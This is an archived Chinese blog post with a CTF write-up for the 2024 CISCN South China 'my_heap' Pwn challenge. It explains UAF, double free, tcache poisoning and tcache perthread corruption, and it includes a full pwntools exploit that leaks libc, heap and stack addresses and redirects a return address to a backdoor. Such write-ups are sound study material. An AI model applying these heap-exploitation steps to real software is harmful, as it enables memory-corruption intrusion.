---
title: 2024ciscn华南分赛区Pwn
author: Berial
blog_name: Berial's Blog
blog_url: https://berial.cn/
source_url: https://berial.cn/posts/2024ciscn%E5%8D%8E%E5%8D%97%E5%88%86%E8%B5%9B%E5%8C%BAPwn.html
published_at: '2024-06-11'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Hexo Theme Redefine
- Pwn
- CISCN
summary: Berial's Blog Of Pwn.
license: 版权归原作者所有
content_hash: sha256:892fcd2c196619366361619365b26cece0182ed2b86a7048602ce043b8df3760
---

> **原文标题**：2024ciscn华南分赛区Pwn
> **作者 / 博客**：Berial（[Berial's Blog](https://berial.cn/)）
> **原文链接**：<https://berial.cn/posts/2024ciscn%E5%8D%8E%E5%8D%97%E5%88%86%E8%B5%9B%E5%8C%BAPwn.html>
> **发布日期**：2024-06-11 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

难评。。。

# my_heap

考点

1、UAF

2、利用python脚本对异或的处理

3、堆指针复用

4、 double free

5、tcache poisoning

6、tcache perthread corruption

## 静态分析

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1718009188083-ec8f9b32-6b0d-4be0-8bbf-fd70a1af99c4.png)

img

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1718009205539-e13bce13-ae02-4c33-859b-ea2098af6bac.png)

img

add：

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1718009218898-873ebab7-339c-413f-8f9f-c0d79183de6d.png)

img

如果不是1就申请0x4f0大小的chunk（利用这个可以防止top chunk合并）

delete：

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1718009248470-a962ae65-7db3-47ed-8d48-a5fa08a83508.png)

img

UAF

show：

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1718009262174-99438811-7403-4e7f-b461-764e68732bcb.png)

img

有一个异或

magic：

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1718009286645-728e033e-90ed-47c4-a53e-a24270e461b5.png)

img

泄露后门函数地址，然后往当前指针堆块写入0x10大小，但只有一次

## 解题过程（及每部分的脚本）

利用magic可以tcache attack，将堆块申请到tcache结构体

首先就是把地址泄露出来

```iseeu
# leak libcbase & heapbase
add(1, 0x500)
menu(1)
sla('which one you choose?\n', str(0))
free()
base = u64(show()) - 0x21ace0
add(1, 0x20)
free()
key = u64(show())
heapbase = key << 12
```

这一部分就是利用UAF，然后再去利用magic清空fd和bk

```iseeu
# leak backdoor & clean bk
magic()
ru("magic address: ")
backdoor = int(io.recv(14), 16)
s(b'\x00'*0x10)
```

再接着利用double free将对申请到heapbase

```iseeu
free()
edit(p64((heapbase + 0x10) ^ key))
add(1, 0x20)
add(1, 0x20)
```

接着就是各种准备

准备

1. 申请到tcache结构体后先释放掉，然后在申请回来，可以一直申请0x280大小来利用
2. 再将tcache结构体释放到tcache
3. 申请0x20大小堆块并释放掉（后期会利用UAF写入environ地址泄露栈地址）
4. 申请0x30大小堆块并释放掉（后期会利用UAF写入返回地址并edit为后门地址）

```iseeu
free()
add(1, 0x280)
free()
edit(p64(0))
add(1, 0x20)
free()
add(1, 0x30)
free()
```

然后将tcache结构体申请回来，利用UAF（tcache perthread corruption）将0x30和0x40的位置设置为两块（但实际现在每个大小里面只有一块）

```iseeu
add(1, 0x280)
free()
edit(b'\x00\x00' + b'\x02\x00' + b'\x02\x00')
```

使用tcache poisoning将environ地址放入0x30大小的tcachebin面，并泄露stack地址

```iseeu
# leak stack
add(1, 0x20)
free()
environ = base + libc.sym['environ']
edit(p64(environ ^ key))
add(1, 0x20)
add(1, 0x20)
stack = u64(show())
```

然后和上面同样的方法将存放堆指针的地址写入0x40大小的tcache，需要算下程序基址，然后将存放返回地址的栈地址放入buf，再edit为backdoor

```iseeu
# change ret_addr
add(1, 0x30)
free()
buf_addr = backdoor - 0x12BE + 0x4040
ret_addr = stack - 0x140
edit(p64(buf_addr ^ key))
add(1, 0x30)
add(1, 0x30)
edit(p64(ret_addr))
edit(p64(backdoor+5))
```

然后就会直接返回到后门函数了。

## exp：

```iseeu
from pwn import *
from LibcSearcher import *
import ctypes
from struct import pack
import numpy as np
from ctypes import *
from math import log
import warnings
banary = "./my_heap"
elf = ELF(banary)
libc = ELF("./libc.so.6")
#libc=ELF("/home/berial/libc/64bit/libc-2.27.so")
#libc=ELF("/home/berial/libc/64bit/libc-2.23.so")
#libc=ELF("/home/berial/libc/32bit/libc-2.27.so")
#libc=ELF("/home/berial/libc/32bit/libc-2.23.so")
#libc=ELF("/home/berial/glibc-all-in-one/libs/2.23-0ubuntu3_amd64/libc-2.23.so")
#libc=ELF("/home/berial/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so")
#libc=ELF("/home/berial/glibc-all-in-one/libs/2.27-3ubuntu1_amd64/libc-2.27.so")
warnings.filterwarnings("ignore", category=BytesWarning)
context(log_level = 'debug', os = 'linux', arch = 'amd64')
#context(log_level = 'debug', os = 'linux', arch = 'i386')

def debug(a=''):
    if a != '':
        gdb.attach(io, a)
        pause()
    else:
        gdb.attach(io)
        pause()
def cal(x, y):
    return ((x - y) + 0x10000) % 0x10000
#----------------------------------------------------------------
s = lambda data : io.send(data)
sl = lambda data : io.sendline(data)
sa = lambda text, data : io.sendafter(text, data)
sla = lambda text, data : io.sendlineafter(text, data)
r = lambda : io.recv()
ru = lambda text : io.recvuntil(text)
rud = lambda text: io.recvuntil(text, drop=True)
rl = lambda : io.recvline()
uu32 = lambda : u32(io.recvuntil(b"\xf7")[-4:].ljust(4, b'\x00'))
uu64 = lambda : u64(io.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00"))
iuu32 = lambda : int(io.recv(10),16)
iuu64 = lambda : int(io.recv(6),16)
uheap = lambda : u64(io.recv(6).ljust(8,b'\x00'))
lg = lambda addr : log.info(addr)
ia = lambda : io.interactive()
lss = lambda s :log.success('\033[1;31;40m%s --> 0x%x \033[0m' % (s, eval(s)))
p = lambda s: print('\033[1;31;40m%s --> 0x%x \033[0m' % (s, eval(s)))
#----------------------------------------------------------------
url = 'hnctf.imxbt.cn:49999'
local = 1
if local:
    io = process(banary)
    #io = process(banary, env={LD_LIBRARY:'./libc.so'})
    #io = process(banary,stdin=PTY,raw=False)
else:
    io = remote(*url.replace(':', ' ').split())
#----------------------------------------------------------------
def menu(num):
    sla("edit\n", str(num))
def add(num, size):
    menu(1)
    sla('which one you choose?\n', str(num))
    sla("size:", str(size))
def show():
    menu(3)
    ru("the data:")
    buf = bytearray(b'\x00' * 8)
    for i in range(7):
        buf[i] = u8(io.recv(1)) ^ ((i + 153) % 0x100)
    return buf
def edit(data):
    menu(4)
    sa('edit data:', data)
def free():
    menu(2)
def magic():
    menu(5)
#----------------------------------------------------------------
# leak libcbase & heapbase
add(1, 0x500)
menu(1)
sla('which one you choose?\n', str(0))
free()
base = u64(show()) - 0x21ace0
add(1, 0x20)
free()
key = u64(show())
heapbase = key << 12
# leak backdoor & clean bk
magic()
ru("magic address: ")
backdoor = int(io.recv(14), 16)
s(b'\x00'*0x10)
# double free
free()
edit(p64((heapbase + 0x10) ^ key))
add(1, 0x20)
add(1, 0x20)

free()
add(1, 0x280)
free()
edit(p64(0))
add(1, 0x20)
free()
add(1, 0x30)
free()
add(1, 0x280)
free()
edit(b'\x00\x00' + b'\x02\x00' + b'\x02\x00')
# leak stack
add(1, 0x20)
free()
environ = base + libc.sym['environ']
edit(p64(environ ^ key))
add(1, 0x20)
add(1, 0x20)
stack = u64(show())
# change ret_addr
add(1, 0x30)
free()
buf_addr = backdoor - 0x12BE + 0x4040
ret_addr = stack - 0x140
edit(p64(buf_addr ^ key))
add(1, 0x30)
add(1, 0x30)
edit(p64(ret_addr))
edit(p64(backdoor+5))

p('ret_addr')
p('buf_addr')
p('stack')
p('environ')
p('backdoor')
p('heapbase')
p('key')
p('base')
debug()
ia()
```
